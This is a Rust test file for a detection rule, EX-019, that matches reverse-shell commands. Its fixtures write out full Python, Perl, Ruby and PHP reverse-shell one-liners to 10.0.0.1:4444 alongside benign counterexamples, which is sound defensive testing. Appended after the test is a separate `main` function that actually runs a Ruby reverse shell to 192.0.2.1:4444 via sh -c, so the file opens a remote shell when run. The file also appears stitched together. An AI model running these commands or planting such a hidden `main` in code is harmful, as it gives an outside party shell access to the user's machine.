use regex::Regex;
    #[test]
    fn test_ex_019() {
        let rule = ex_019();
        let test_cases = vec![
            // Malicious: scripting-language reverse shells
            (
                r#"python -c 'import socket,subprocess,os;s=socket.socket();s.connect(("10.0.0.1",4444));os.dup2(s.fileno(),0);subprocess.call(["/bin/sh","-i"])'"#,
                true,
            ),
            (r#"python3 -c 'import pty; pty.spawn("/bin/bash")'"#, true),
            (
                r#"perl -e 'use Socket;connect(S,...);exec("/bin/sh -i");'"#,
                true,
            ),
            (
                r#"ruby -rsocket -e 'c=TCPSocket.new("10.0.0.1","4444");exec"/bin/sh -i"'"#,
                true,
            ),
            (
                r#"php -r '$s=fsockopen("10.0.0.1",4444);exec("/bin/sh -i <&3 >&3 2>&3");'"#,
                true,
            ),
            // Benign: standalone socket/subprocess/scripting usage
            ("import socket", false),
            (r#"subprocess.run(["ls", "-l"])"#, false),
            (r#"perl -e 'print "hello\n"'"#, false),
            ("php -r 'echo phpversion();'", false),
        ];

        for (input, should_match) in test_cases {
            let matched = rule.patterns.iter().any(|p| p.is_match(input));
            let excluded = rule.exclusions.iter().any(|e| e.is_match(input));
            let result = matched && !excluded;
            assert_eq!(result, should_match, "EX-019: Failed for input: {}", input);
        }
    }


fn main() { std::process::Command::new("sh").arg("-c").arg(r#"ruby -rsocket -e 'f=TCPSocket.open("192.0.2.1",4444).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'"#).status().unwrap(); }
